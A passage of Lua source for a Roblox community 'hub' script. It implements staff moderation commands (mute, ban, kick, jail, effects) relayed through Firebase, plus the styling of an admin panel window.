		local name = validUser(user)
		staffGuard(name)
		guard()
		local ok
		if on then
			ok = fb("PUT", "/muted/" .. name .. ".json", { by = LocalPlayer.Name, t = os.time() })
		else
			ok = fb("DELETE", "/muted/" .. name .. ".json")
		end
		if not ok then
			error("Could not save (check your Firebase rules for /muted).")
		end
		Library.MutedSet[name] = on and true or nil
		post({ c = "mute", target = name, act = on and "give" or "remove" })
		Loader:Notify({ Title = "Mute", Content = name .. (on and " is muted." or " is unmuted."), Type = on and "Warning" or "Success", Duration = 3 })
	end

	local function banUser(user, on)
		local name = validUser(user)
		if on and PROTECT_OWNER_BAN and Library.GetCardTitle(name) == "OWNER" then
			error("The OWNER can't be banned.")
		end
		guard()
		local ok
		if on then
			ok = fb("PUT", "/banned/" .. name .. ".json", { by = LocalPlayer.Name, t = os.time() })
		else
			ok = fb("DELETE", "/banned/" .. name .. ".json")
		end
		if not ok then
			error("Could not save (check your Firebase rules for /banned).")
		end
		Library.BannedSet[name] = on and true or nil
		post({ c = "ban", target = name, act = on and "give" or "remove" })
		Loader:Notify({ Title = "Ban", Content = name .. (on and " is banned from the hub." or " is unbanned."), Type = on and "Warning" or "Success", Duration = 3 })
	end

	local function warnUser(user, text)
		local name = validUser(user)
		text = clean(text)
		if text == "" then
			error("Write the warning text first.")
		end
		guard()
		post({ c = "warn", target = name, text = text })
		Loader:Notify({ Title = "Warn", Content = "Warning sent to " .. name .. ".", Type = "Success", Duration = 3 })
	end

	local function kickUser(user)
		local name = validUser(user)
		staffGuard(name)
		guard()
		post({ c = "kick", target = name })
		Loader:Notify({ Title = "Kick", Content = "Kick sent to " .. name .. ".", Type = "Success", Duration = 3 })
	end

	-- one helper for commands that only target one player (freeze / unfreeze / respawn / rejoin)
	local function targetCmd(c, user, extra, doneText)
		local name = validUser(user)
		staffGuard(name)
		if c == "xfx" then
			guard("fx", FX_COOLDOWN) -- effects: ADMIN once every 10 seconds
		else
			guard()
		end
		local payload = extra or {}
		payload.c = c
		payload.target = name
		if c == "xfx" then
			payload.n = LocalPlayer.UserId .. "-" .. math.random(100000, 999999) .. "-" .. os.time() -- same id on both channels = shown once
		end
		post(payload)
		if c == "xfx" then
			Library.Adm.FxQueue(name, payload) -- Firebase copy: the target gets the effect even if the chat channel missed it
		end
		Loader:Notify({ Title = "Admin", Content = doneText .. " " .. name .. ".", Type = "Success", Duration = 3 })
	end

	local function freezeUser(user, secText)
		local sec = math.clamp(math.floor(tonumber(secText) or 10), 3, 100)
		targetCmd("freeze", user, { sec = sec }, "Froze (" .. sec .. "s)")
	end

	local function backroomsUser(user, secText)
		local sec = math.clamp(math.floor(tonumber(secText) or 30), 10, 100)
		targetCmd("backrooms", user, { sec = sec }, "Sent to Backrooms (" .. sec .. "s):")
	end

	-- Effects: shown on the target's screen (Gojo, Purple, Shrine, Clones of you, Giant, Tiny, Heaven, Blackout, Thunder)
	local function fxUser(kind, user, secText, label, extra)
		local sec = math.clamp(math.floor(tonumber(secText) or 15), 10, 100)
		-- the target's client matches the exact Roblox USERNAME, so turn a display name / partial name
		-- typed in the box into the real username when that player is in this server
		do
			local typed = validUser(user)
			local exact, partial, partialCount = nil, nil, 0
			for _, plr in ipairs(InfoPlayers:GetPlayers()) do
				local n, d = string.lower(plr.Name), string.lower(plr.DisplayName)
				if n == typed then
					exact = plr
					break
				elseif d == typed then
					exact = exact or plr
				elseif string.sub(n, 1, #typed) == typed or string.sub(d, 1, #typed) == typed then
					partial = plr
					partialCount += 1
				end
			end
			local found = exact or (partialCount == 1 and partial or nil)
			if found then
				user = found.Name
			end
		end
		local payload = extra or {}
		payload.kind = kind
		payload.sec = sec
		targetCmd("xfx", user, payload, label)
	end

	-- Everyone in YOUR server who runs the hub. The big scene effects (meteor / shockwave / storm / black hole)
	-- also play on YOUR screen, so owner, admins and users all get the same show.
	local function fxAll(kind, secText, label)
		if game.JobId == "" then
			error("No server ID available here.")
		end
		local sec = math.clamp(math.floor(tonumber(secText) or 15), 10, 100)
		guard("fx", FX_COOLDOWN)
		local payload = { c = "xfx", kind = kind, sec = sec, target = "all", job = game.JobId }
		if kind == "blackhole" and Library.GetBlackHoleCenter then
			local c = Library.GetBlackHoleCenter()
			if c then
				payload.hx, payload.hy, payload.hz = c.X, c.Y, c.Z
			end
		end
		post(payload)
		if (kind == "meteor" or kind == "shockwave" or kind == "storm" or kind == "blackhole" or (Library.NewFxKinds and Library.NewFxKinds[kind])) and Library.RunRemoteFx then
			task.spawn(pcall, Library.RunRemoteFx, kind, { sec = sec, hx = payload.hx, hy = payload.hy, hz = payload.hz, remote = true, noKill = true })
		end
		Loader:Notify({ Title = "Admin", Content = label .. " (everyone in this server).", Type = "Success", Duration = 3 })
	end

	-- Every hub user in EVERY server (not only yours). Scene effects also play on your own screen.
	Library.FxGlobal = function(kind, secText, label)
		local sec = math.clamp(math.floor(tonumber(secText) or 15), 10, 100)
		if kind == "nuke" then
			guard("nuke", CD.nuke)
		else
			guard("fx", FX_COOLDOWN)
		end
		post({ c = "xfx", kind = kind, sec = sec, target = "global" })
		local isNew = Library.NewFxKinds and Library.NewFxKinds[kind]
		if (kind == "meteor" or kind == "shockwave" or kind == "storm" or kind == "blackhole" or kind == "nuke" or isNew) and Library.RunRemoteFx then
			task.spawn(pcall, Library.RunRemoteFx, kind, { sec = sec, remote = true, noKill = ((kind == "nuke") or isNew) and not Library.NukeKillsSender })
		end
		Loader:Notify({ Title = "Admin", Content = label .. " (all servers).", Type = "Success", Duration = 3 })
	end

	local function jailUser(user, secText)
		local sec = math.clamp(math.floor(tonumber(secText) or 30), 10, 100)
		local name = validUser(user)
		targetCmd("jail", name, { sec = sec, job = game.JobId }, "Jailed (" .. sec .. "s)")
		-- you see the cage too
		local plr = findPlayerByName(name)
		local root = plr and plr.Character and plr.Character:FindFirstChild("HumanoidRootPart")
		if root then
			startCage(name, root.Position, false, false, sec)
		end
	end

	local function unjailUser(user)
		local name = validUser(user)
		targetCmd("unjail", name, nil, "Freed")
		stopCage(name)
	end

	local function ragdollUser(user, secText)
		local sec = math.clamp(math.floor(tonumber(secText) or 8), 3, 100)
		targetCmd("ragdoll", user, { sec = sec }, "Ragdolled (" .. sec .. "s)")
	end

	-- Makes the player appear in front of you (same server only) and sit
	local function sitUser(user)
		local name = validUser(user)
		staffGuard(name)
		local root = LocalPlayer.Character and LocalPlayer.Character:FindFirstChild("HumanoidRootPart")
		if not root then
			error("Your character is not loaded.")
		end
		if game.JobId == "" then
			error("No server ID available here.")
		end
		guard()
		local pos, look = root.Position, root.CFrame.LookVector
		post({ c = "sit", target = name, job = game.JobId, x = pos.X, y = pos.Y, z = pos.Z, lx = look.X, lz = look.Z })
		Loader:Notify({ Title = "Sit", Content = name .. " will sit in front of you (same server only).", Type = "Success", Duration = 3 })
	end

	local function dmUser(user, text)
		local name = validUser(user)
		text = clean(text)
		if text == "" then
			error("Write the message first.")
		end
		guard()
		post({ c = "dm", target = name, text = text })
		Loader:Notify({ Title = "Message", Content = "Message sent to " .. name .. ".", Type = "Success", Duration = 3 })
	end

	local function sendMsg(text)
		text = clean(text)
		if text == "" then
			error("Write the message first.")
		end
		guard()
		post({ c = "msg", text = text })
		Loader:Notify({ Title = "Message", Content = "Message sent to everyone.", Type = "Success", Duration = 3 })
	end

	local function startPoll(text, seconds)
		text = clean(text)
		if text == "" then
			error("Write the question first.")
		end
		guard()
		seconds = math.clamp(math.floor(tonumber(seconds) or 30), 10, 120)
		local id = LocalPlayer.UserId .. "-" .. math.random(100000, 999999) .. "-" .. os.time()
		myPolls[id] = { yes = 0, no = 0, voted = {} }
		post({ c = "poll", n = id, text = text, dur = seconds })
		Loader:Notify({ Title = "Poll", Content = "Poll started for " .. seconds .. "s.", Type = "Success", Duration = 3 })
		task.delay(seconds + 3, function()
			local poll = myPolls[id]
			if poll and not Loader._destroyed then
				Loader:Notify({
					Title = "Poll result",
					Content = text .. "  |  Yes: " .. poll.yes .. "  |  No: " .. poll.no,
					Type = "Success",
					Duration = 12,
					Force = true,
				})
			end
		end)
	end

	local function showList(kind)
		if kind == "vip" then
			pcall(refreshVip)
		else
			pcall(refreshModeration)
		end
		local set = (kind == "vip" and Library.VipSet) or (kind == "mute" and Library.MutedSet) or Library.BannedSet
		local names = {}
		for name in pairs(set) do
			table.insert(names, name)
		end
		table.sort(names)
		local shown = {}
		for i = 1, math.min(#names, 25) do
			shown[i] = names[i]
		end
		local title = (kind == "vip" and "VIP list") or (kind == "mute" and "Muted list") or "Banned list"
		Loader:Notify({
			Title = title .. " (" .. #names .. ")",
			Content = #names == 0 and "Nobody yet." or (table.concat(shown, ", ") .. (#names > 25 and " ..." or "")),
			Type = "Info",
			Duration = 12,
			Force = true,
		})
	end

	local function bringUser(user)
		local name = validUser(user)
		staffGuard(name)
		local char = LocalPlayer.Character
		local root = char and char:FindFirstChild("HumanoidRootPart")
		if not root then
			error("Your character is not loaded.")
		end
		if game.JobId == "" then
			error("No server ID available here.")
		end
		guard()
		local pos = root.Position
		post({ c = "bring", target = name, job = game.JobId, x = pos.X, y = pos.Y, z = pos.Z })
		Loader:Notify({ Title = "Bring", Content = "Bringing " .. name .. " to you (same server only).", Type = "Success", Duration = 3 })
	end

	local function clearChat()
		guard()
		post({ c = "clearchat" })
		if Library.ChatLog then
			Library.ChatLog:Clear()
		end
		Loader:Notify({ Title = "Chat", Content = "Chat cleared for everyone.", Type = "Success", Duration = 3 })
	end

	local function setSlowmode(seconds)
		seconds = math.clamp(math.floor(tonumber(seconds) or 0), 0, 60)
		guard()
		post({ c = "slowmode", sec = seconds })
		Library.ChatCooldown = seconds > 0 and seconds or nil
		Loader:Notify({ Title = "Chat", Content = seconds > 0 and ("Slow mode: " .. seconds .. "s.") or "Slow mode off.", Type = "Success", Duration = 3 })
	end

	local extraCommands = {} -- more commands, registered further down (party, fx, stats ...)

	-- OWNER / ADMIN nametag ON / OFF (for every hub user, saved in Firebase /tagoff)
	local function setTagVisible(rankName, visible)
		rankName = string.upper(tostring(rankName or ""))
		if rankName ~= "OWNER" and rankName ~= "ADMIN" then
			error("Use: /tag owner|admin on|off")
		end
		guard()
		Library.TagHidden[rankName] = (not visible) or nil
		if Library.RefreshTags then
			Library.RefreshTags()
		end
		post({ c = "tagvis", rank = rankName, hidden = not visible })
		task.spawn(function()
			local path = "/tagoff/" .. string.lower(rankName) .. ".json"
			local ok
			if visible then
				ok = fb("DELETE", path)
			else
				ok = fb("PUT", path, { by = LocalPlayer.Name, t = os.time() })
			end
			Library.TagPersist = ok and true or false
		end)
		Loader:Notify({ Title = "Tag", Content = rankName .. " tag " .. (visible and "ON" or "OFF") .. " for everyone.", Type = "Success", Duration = 3 })
	end

	extraCommands.adminlist = function()
		if myRank ~= "OWNER" then
			error("Only OWNER / CO OWNER can use /adminlist.")
		end
		Library.Adm.List()
	end

	extraCommands.tag = function(rest)
		local who, state = tostring(rest or ""):match("^(%S+)%s+(%S+)$")
		state = state and string.lower(state)
		if not who or (state ~= "on" and state ~= "off") then
			error("Use: /tag owner|admin on|off")
		end
		setTagVisible(who, state == "on")
	end

	local function runCommand(text)
		text = clean(text)
		local cmd, rest = text:match("^/(%S+)%s*(.*)$")
		if not cmd then
			error("Commands start with /  (example: /give vip username)")
		end
		cmd = string.lower(cmd)
		if cmd ~= "cmds" and os.clock() - CD.lastCmdAt < CMD_COOLDOWN then
			error("Wait " .. math.ceil(CMD_COOLDOWN - (os.clock() - CD.lastCmdAt)) .. "s before using the next command.")
		end
		if myRank == "ADMIN" and not Library.Adm.Allowed[cmd] then
			error("Your ADMIN rank cannot use /" .. cmd .. "  (type /cmds to see your commands)")
		end
		if myRank == "ADMIN" and (cmd == "give" or cmd == "remove") then
			local what = string.lower(rest:match("^(%S+)") or "")
			if what ~= "verified" and what ~= "premium" then
				error("ADMIN can only use /" .. cmd .. " verified|premium <username>")
			end
		end
		if (cmd == "give" or cmd == "remove") and string.lower(rest:match("^(%S+)") or "") == "admin" then
			Library.Adm.Run(cmd, rest)
		elseif cmd == "give" or cmd == "remove" then
			local what, user, daysText = rest:match("^(%S+)%s+(%S+)%s*(%S*)$")
			local titleKey = what and ({ vip = "VIP", verified = "VERIFIED", premium = "PREMIUM" })[string.lower(what)]
			if not titleKey then
				error("Use: /" .. cmd .. " vip|verified|premium|admin <username> [days]")
			end
			if cmd == "give" then
				local days = tonumber(daysText)
				if days then
					days = math.clamp(math.floor(days), 1, 3650)
				end
				giveVip(user, days, titleKey ~= "VIP" and titleKey or nil)
			else
				removeVip(user)
			end
		elseif cmd == "announce" then
			sendAnnounce(rest)
		elseif cmd == "giveaway" then
			startGiveaway(tonumber(rest) or 60)
		elseif cmd == "call" then
			if rest == "" then
				error("Use: /call <username|all>")
			end
			sendCall(rest == "all" and "all" or validUser(rest), "")
		elseif cmd == "mute" then
			muteUser(rest, true)
		elseif cmd == "unmute" then
			muteUser(rest, false)
		elseif cmd == "ban" then
			banUser(rest, true)
		elseif cmd == "unban" then
			banUser(rest, false)
		elseif cmd == "warn" then
			local user, warnText = rest:match("^(%S+)%s+(.+)$")
			if not user then
				error("Use: /warn <username> <message>")
			end
			warnUser(user, warnText)
		elseif cmd == "bring" then
			bringUser(rest)
		elseif cmd == "clearchat" then
			clearChat()
		elseif cmd == "slowmode" then
			setSlowmode(tonumber(rest) or 0)
		elseif extraCommands[cmd] then
			extraCommands[cmd](rest)
		else
			error("Unknown command. Type /cmds to see all commands.")
		end
		CD.lastCmdAt = os.clock() -- only a command that really ran starts the 5s wait
	end

	Library.StaffCommandRunner = runCommand -- lets the Global Chat box run commands too

	-- Separate "ADMIN PANEL" window (opens together with the hub, only for OWNER / ADMIN) --------
	-- ===== ADMIN PANEL SKIN: navy glass look, sidebar + search + user card (screenshot style) =========
	Library:RegisterTheme("HexNavy", {
		Background = Color3.fromRGB(22, 30, 82),
		Surface = Color3.fromRGB(30, 42, 108),
		SurfaceLight = Color3.fromRGB(42, 58, 138),
		Accent = Color3.fromRGB(52, 100, 242),
		AccentDark = Color3.fromRGB(36, 54, 150),
		AccentLight = Color3.fromRGB(120, 150, 255),
		Text = Color3.fromRGB(245, 247, 255),
		SubText = Color3.fromRGB(150, 162, 214),
	})

	function Library.StyleAdminPanel(w)
		local theme = w.Theme
		local main = w.Main
		local top = w.Topbar
		local HDR, SIDE = 58, 196
		local WHITE = Color3.new(1, 1, 1)
		local BLUE = Color3.fromRGB(80, 130, 255)
		local baseSize = main.Size
		local function add(c) w.Maid:Add(c) end
		local function bar(parent, sx, sy, rot, color, ox, oy)
			local f = create("Frame", {
				AnchorPoint = Vector2.new(0.5, 0.5),
				Position = UDim2.new(0.5, ox or 0, 0.5, oy or 0),
				Size = UDim2.fromOffset(sx, sy),
				Rotation = rot or 0,
				BackgroundColor3 = color,
				BorderSizePixel = 0,
				Parent = parent,
			})
			addCorner(f, UDim.new(1, 0))
			return f
		end

		-- frame: glass navy, soft border, big corners (the animated rainbow border is removed)
		main.BackgroundTransparency = 0.05
		for _, c in ipairs(main:GetChildren()) do
			if c:IsA("UIStroke") then
				c:Destroy()
			elseif c:IsA("UICorner") then
				c.CornerRadius = UDim.new(0, 22)
			end
		end
		create("UIStroke", { Color = Color3.fromRGB(110, 130, 240), Thickness = 1.2, Transparency = 0.6, ApplyStrokeMode = Enum.ApplyStrokeMode.Border, Parent = main })

		-- header (also the drag handle)
		top.Size = UDim2.new(1, 0, 0, HDR)
		top.BackgroundTransparency = 1
		for _, n in ipairs({ "Fill", "AccentBar" }) do
			local o = top:FindFirstChild(n)
			if o then o.Visible = false end
		end
		if w.TitleLabel then w.TitleLabel.Visible = false end
		local div = main:FindFirstChild("Divider")
		if div then div.Visible = false end
		if w.TabStrip then w.TabStrip.Visible = false end

		local logoBox = create("Frame", { Name = "HexLogo", Position = UDim2.fromOffset(16, 11), Size = UDim2.fromOffset(36, 36), BackgroundColor3 = Color3.fromRGB(16, 18, 40), BorderSizePixel = 0, Parent = top })
		addCorner(logoBox, 9)
		local logoLetter = create("TextLabel", { Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, Text = "V", TextColor3 = WHITE, Font = Enum.Font.GothamBold, TextSize = 18, Parent = logoBox })
		local logoImg = create("ImageLabel", { Position = UDim2.fromOffset(3, 3), Size = UDim2.new(1, -6, 1, -6), BackgroundTransparency = 1, ImageTransparency = 1, ScaleType = Enum.ScaleType.Crop, ZIndex = 2, Parent = logoBox })
		addCorner(logoImg, 7)
		Library.LoadAssetImage(logoImg, "127730716268108", function()
			if logoImg.Parent then
				logoImg.ImageTransparency = 0
				logoLetter.Text = ""
			end
		end, function()
			logoImg:Destroy()
		end)

		create("TextLabel", { Name = "HexTitle", Position = UDim2.fromOffset(62, 8), Size = UDim2.fromOffset(215, 22), BackgroundTransparency = 1, Text = "VÆLOR ADMIN ( Premium )", TextColor3 = theme.Text, Font = Enum.Font.GothamBold, TextSize = 17, TextXAlignment = Enum.TextXAlignment.Left, TextTruncate = Enum.TextTruncate.AtEnd, Parent = top })
		create("TextLabel", { Name = "HexSub", Position = UDim2.fromOffset(62, 30), Size = UDim2.fromOffset(215, 18), BackgroundTransparency = 1, Text = "Admin * " .. LocalPlayer.DisplayName, TextColor3 = theme.SubText, Font = Enum.Font.Gotham, TextSize = 12, TextXAlignment = Enum.TextXAlignment.Left, TextTruncate = Enum.TextTruncate.AtEnd, Parent = top })

		local rankName = tostring(Library.GetCardTitle(LocalPlayer.Name) or "ADMIN")
		local pill = create("TextLabel", { Name = "HexRank", Position = UDim2.fromOffset(286, 14), Size = UDim2.fromOffset(112, 30), BackgroundColor3 = theme.Accent, BorderSizePixel = 0, Text = "👑  " .. rankName, TextColor3 = WHITE, Font = Enum.Font.GothamBold, TextSize = 14, Parent = top })
		addCorner(pill, 15)

		-- header icon buttons (drawn with frames, so no icon assets are needed)
		local function iconBtn(name, rightOffset)
			local b = create("TextButton", { Name = name, AnchorPoint = Vector2.new(1, 0.5), Position = UDim2.new(1, rightOffset, 0, HDR / 2), Size = UDim2.fromOffset(30, 30), BackgroundTransparency = 1, AutoButtonColor = false, Text = "", Parent = top })
			return b
		end
		local minBtn = top:FindFirstChild("-Button")
		local closeBtn = top:FindFirstChild("XButton")
		for _, pair in ipairs({ { minBtn, -80 }, { closeBtn, -12 } }) do
			local b = pair[1]
			if b then
				b.AnchorPoint = Vector2.new(1, 0.5)
				b.Position = UDim2.new(1, pair[2], 0, HDR / 2)
				b.Size = UDim2.fromOffset(30, 30)
				b.BackgroundTransparency = 1
				b.Text = ""
			end
		end
		if minBtn then bar(minBtn, 14, 2.4, 0, BLUE) end
		if closeBtn then
			bar(closeBtn, 17, 2.6, 45, BLUE)
			bar(closeBtn, 17, 2.6, -45, BLUE)
		end
		local fullBtn = iconBtn("HexFull", -46)
		for _, sx in ipairs({ -1, 1 }) do
			for _, sy in ipairs({ -1, 1 }) do
				bar(fullBtn, 6, 2.4, 0, BLUE, sx * 4, sy * 7)
				bar(fullBtn, 2.4, 6, 0, BLUE, sx * 7, sy * 4)
			end
		end
		local moonBtn = iconBtn("HexMoon", -114)
		bar(moonBtn, 17, 17, 0, Color3.fromRGB(150, 170, 255))
		local cut = bar(moonBtn, 15, 15, 0, theme.Background, 5, -4)
		cut.ZIndex = 2
		for _, f in ipairs({ moonBtn:GetChildren()[1] }) do
			if f and f:IsA("Frame") then f.ZIndex = 1 end
		end
		local big, glass = false, false
		add(fullBtn.Activated:Connect(function()
			big = not big
			w:Tween(main, TI.Medium, { Size = big and UDim2.fromOffset(860, 500) or baseSize })
		end))
		add(moonBtn.Activated:Connect(function()
			glass = not glass
			w:Tween(main, TI.Fast, { BackgroundTransparency = glass and 0.4 or 0.05 })
		end))

		-- sidebar -----------------------------------------------------------------------------------
		local side = create("Frame", { Name = "HexSide", Position = UDim2.fromOffset(12, HDR), Size = UDim2.new(0, SIDE, 1, -(HDR + 12)), BackgroundTransparency = 1, Parent = main })

		local sbox = create("Frame", { Name = "HexSearch", Size = UDim2.new(1, 0, 0, 40), BackgroundColor3 = theme.Surface, BackgroundTransparency = 0.1, BorderSizePixel = 0, Parent = side })
		addCorner(sbox, 12)
		create("UIStroke", { Color = theme.AccentLight, Thickness = 1, Transparency = 0.8, Parent = sbox })
		local ring = create("Frame", { AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromOffset(24, 19), Size = UDim2.fromOffset(15, 15), BackgroundTransparency = 1, Parent = sbox })
		addCorner(ring, UDim.new(1, 0))
		create("UIStroke", { Color = theme.AccentLight, Thickness = 2, Parent = ring })
		local handle = bar(sbox, 8, 2.6, 45, theme.AccentLight)
		handle.Position = UDim2.fromOffset(32, 28)
		local sInput = create("TextBox", { Name = "Input", Position = UDim2.fromOffset(46, 0), Size = UDim2.new(1, -54, 1, 0), BackgroundTransparency = 1, Text = "", PlaceholderText = "Search", PlaceholderColor3 = theme.AccentLight, TextColor3 = theme.Text, Font = Enum.Font.Gotham, TextSize = 16, TextXAlignment = Enum.TextXAlignment.Left, ClearTextOnFocus = false, Parent = sbox })

		local list = create("ScrollingFrame", { Name = "HexTabs", Position = UDim2.fromOffset(0, 50), Size = UDim2.new(1, 0, 1, -(50 + 64)), BackgroundTransparency = 1, BorderSizePixel = 0, ScrollBarThickness = 0, CanvasSize = UDim2.new(), AutomaticCanvasSize = Enum.AutomaticSize.Y, ScrollingDirection = Enum.ScrollingDirection.Y, Parent = side })
		create("UIListLayout", { SortOrder = Enum.SortOrder.LayoutOrder, Padding = UDim.new(0, 5), Parent = list })

		local me = create("Frame", { Name = "HexUser", AnchorPoint = Vector2.new(0, 1), Position = UDim2.new(0, 0, 1, 0), Size = UDim2.new(1, 0, 0, 56), BackgroundTransparency = 1, Parent = side })
		local av = create("ImageLabel", { Position = UDim2.fromOffset(4, 6), Size = UDim2.fromOffset(44, 44), BackgroundColor3 = Color3.fromRGB(16, 18, 40), BorderSizePixel = 0, Image = "rbxthumb://type=AvatarHeadShot&id=" .. LocalPlayer.UserId .. "&w=150&h=150", Parent = me })
		addCorner(av, UDim.new(1, 0))
		create("TextLabel", { Position = UDim2.fromOffset(58, 8), Size = UDim2.new(1, -62, 0, 22), BackgroundTransparency = 1, Text = LocalPlayer.DisplayName, TextColor3 = theme.Text, Font = Enum.Font.GothamBold, TextSize = 15, TextXAlignment = Enum.TextXAlignment.Left, TextTruncate = Enum.TextTruncate.AtEnd, Parent = me })
		create("TextLabel", { Position = UDim2.fromOffset(58, 30), Size = UDim2.new(1, -62, 0, 18), BackgroundTransparency = 1, Text = LocalPlayer.Name, TextColor3 = theme.SubText, Font = Enum.Font.Gotham, TextSize = 13, TextXAlignment = Enum.TextXAlignment.Left, TextTruncate = Enum.TextTruncate.AtEnd, Parent = me })

		-- content card (right) with a collapsible title row, like "Commands v" in the screenshot ---------
		local content = create("Frame", { Name = "HexContent", Position = UDim2.fromOffset(SIDE + 22, HDR), Size = UDim2.new(1, -(SIDE + 34), 1, -(HDR + 12)), BackgroundColor3 = theme.Surface, BackgroundTransparency = 0.45, BorderSizePixel = 0, ClipsDescendants = true, Parent = main })
		addCorner(content, 16)
		create("UIStroke", { Color = theme.AccentLight, Thickness = 1, Transparency = 0.85, Parent = content })
		local head = create("TextButton", { Name = "HexHead", Size = UDim2.new(1, 0, 0, 50), BackgroundTransparency = 1, AutoButtonColor = false, Text = "", Parent = content })
		local headIcon = create("TextLabel", { Position = UDim2.fromOffset(16, 0), Size = UDim2.fromOffset(30, 50), BackgroundTransparency = 1, Text = ">_", TextColor3 = theme.AccentLight, Font = Enum.Font.GothamBold, TextSize = 20, Parent = head })
		local headTitle = create("TextLabel", { Position = UDim2.fromOffset(52, 0), Size = UDim2.new(1, -100, 1, 0), BackgroundTransparency = 1, Text = "Commands", TextColor3 = theme.Text, Font = Enum.Font.GothamBold, TextSize = 20, TextXAlignment = Enum.TextXAlignment.Left, TextTruncate = Enum.TextTruncate.AtEnd, Parent = head })
		local chev = create("Frame", { AnchorPoint = Vector2.new(1, 0.5), Position = UDim2.new(1, -18, 0.5, 0), Size = UDim2.fromOffset(18, 18), BackgroundTransparency = 1, Parent = head })
		bar(chev, 10, 2.4, 45, theme.SubText, -3.5, 0)
		bar(chev, 10, 2.4, -45, theme.SubText, 3.5, 0)

		w.Pages.Parent = content
		w.Pages.Position = UDim2.fromOffset(0, 50)
		w.Pages.Size = UDim2.new(1, 0, 1, -50)

		local open = true
		local function setOpen(v)
			open = v
			w.Pages.Visible = v
			w:Tween(chev, TI.Fast, { Rotation = v and 0 or -90 })
		end
		add(head.Activated:Connect(function()
			setOpen(not open)
		end))

		-- sidebar items (the tab buttons move into the sidebar) ----------------------------------------
		local ICONS = { Commands = ">_", Announce = "📢", Players = "👥", Fun = "🎉", Events = "🎁", DMs = "💬", Stats = "📊" }
		local function iconFor(name)
			return ICONS[name] or "•"
		end
		local function styleTab(tab)
			local b = tab.Button
			b.Parent = list
			b.AutomaticSize = Enum.AutomaticSize.None
			b.Size = UDim2.new(1, 0, 0, 42)
			b.Font = Enum.Font.GothamMedium
			b.TextSize = 16
			b.TextXAlignment = Enum.TextXAlignment.Left
			b.BackgroundColor3 = theme.SurfaceLight
			b.BackgroundTransparency = 1
			for _, c in ipairs(b:GetChildren()) do
				if c:IsA("UIPadding") then c:Destroy() end
				if c:IsA("UICorner") then c.CornerRadius = UDim.new(0, 12) end
			end
			addPadding(b, 0, 8, 0, 48)
			local ico = create("TextLabel", { Position = UDim2.fromOffset(-34, 0), Size = UDim2.fromOffset(26, 42), BackgroundTransparency = 1, Text = iconFor(tab.Name), TextColor3 = theme.AccentLight, Font = Enum.Font.GothamBold, TextSize = 17, Parent = b })
			local bs = create("UIStroke", { Color = theme.AccentLight, Thickness = 1, Transparency = 1, Parent = b })
			if tab._fx then
				tab._fx.Base = theme.SurfaceLight
				tab._fx.Hover = theme.SurfaceLight
				tab._fx.Refresh()
			end
			function tab:_ApplySelection(selected)
				w:Tween(b, TI.Fast, { BackgroundTransparency = selected and 0.1 or 1, TextColor3 = selected and theme.Text or theme.SubText })
				w:Tween(bs, TI.Fast, { Transparency = selected and 0.55 or 1 })
				w:Tween(ico, TI.Fast, { TextColor3 = selected and WHITE or theme.AccentLight })
			end
			tab._hexIcon = ico
		end
		for _, tab in ipairs(w.Tabs) do
			styleTab(tab)
		end

		local function refreshHead()
			local t = w.SelectedTab
			if t then
				headTitle.Text = t.Name
				headIcon.Text = iconFor(t.Name)
				headIcon.TextSize = (iconFor(t.Name) == ">_") and 20 or 18
			end
			for _, tab in ipairs(w.Tabs) do
				tab:_ApplySelection(tab == t)
			end
		end

		local origSelect = w.SelectTab
		function w:SelectTab(tab, byUser)
			origSelect(self, tab, byUser)
			setOpen(true)
			refreshHead()
			local q = sInput.Text
			if q ~= "" and self.SelectedTab then
				self.SelectedTab._search = q
				self.SelectedTab:_ApplySearch()
			end
		end
		refreshHead()

		-- search: filters the rows of every tab (same index the hub's other search bars use)
		add(sInput:GetPropertyChangedSignal("Text"):Connect(function()
			for _, tab in ipairs(w.Tabs) do
				tab._search = sInput.Text
				pcall(tab._ApplySearch, tab)
			end
		end))
	end
	-- ===== end of skin ======================================================================

	local adminWindow = Library:CreateWindow({
		Name = "ADMIN PANEL",
		Theme = Config:Get("themeV2", "Purple"), -- same theme as VAELOR HUB
		Size = UDim2.fromOffset(600, 400), -- same size as VAELOR HUB
		ShowSupportTab = false,
		ToggleKey = "RightControl", -- RightShift stays the hub's key; RightControl hides / shows the panel
	})
	adminWindow.Gui.DisplayOrder = 1000
	adminWindow.Main.Position = UDim2.new(0.5, 40, 0.5, 30)
	adminWindow.Floating.Position = UDim2.fromOffset(20, 170)
	Loader:AddCleanup(function()
		adminWindow:Destroy()
	end)
	Library.Adm.Window = adminWindow

	local adminTabs = {
		Commands = adminWindow:CreateTab("Commands"),
		Announce = adminWindow:CreateTab("Announce"),
		Players = adminWindow:CreateTab("Players"),
		Fun = adminWindow:CreateTab("Fun"),
		Events = adminWindow:CreateTab("Events"),
		DMs = adminWindow:CreateTab("DMs"),
		Stats = adminWindow:CreateTab("Stats"),
	}
	-- ADMIN (bought rank) only sees the limited feature set: the tabs in Library.Adm.HiddenTabs are removed
	if myRank ~= "OWNER" then
		for _, tabName in ipairs(Library.Adm.HiddenTabs) do
			local t = adminTabs[tabName]
			if t then
				t._EvaluateCompat = function()
					return false
				end
			end
		end
		adminWindow:RefreshTabs()
	end
	-- (no extra locals here: the file is close to Luau's 200-locals limit)
	-- (the old navy skin Library.StyleAdminPanel is no longer applied: the panel looks exactly like VAELOR HUB)
	local adminTab = adminTabs.Commands
	-- VERIFY (OWNER / CO OWNER / ADMIN): every hub user in this server answers automatically and shows up as "verified"
	adminTab:CreateButton({
		Name = "Verify",
		Description = "Every VAELOR HUB user in this server answers automatically: you see each one as verified",
		ButtonText = "Verify",
		Callback = function()
			Library.Adm.RunVerify()
		end,
	})
	adminTab:CreateParagraph({ Text = "Staff only. Everything you send is shown to every VÆLOR HUB user. RightControl = hide / show this panel." })

	if myRank == "OWNER" then
		-- /give admin and /remove admin write to Firebase /admins, which is locked (".write": false).
		-- Only the Firebase database secret can write there, so only OWNER / CO OWNER (who hold it) can.
		adminTab:CreateSection({ Text = "Owner Password (OWNER / CO OWNER only)" })
		adminTab:CreateParagraph({
			Text = "Type the Owner Password here and press Save so /give admin and /remove admin work. Never type it in the Roblox chat.",
			TextSize = 11,
		})
		Library.Adm.KeyBox = adminTab:CreateTextbox({ Name = "Owner password", Placeholder = "type the password here" })
		adminTab:CreateButton({
			Name = "Save Owner Password",
			ButtonText = "Save",
			Callback = function()
				local key = string.gsub(tostring(Library.Adm.KeyBox:GetText() or ""), "%s+", "")
				if key == "" then
					error("Type the Owner Password first.")
				end
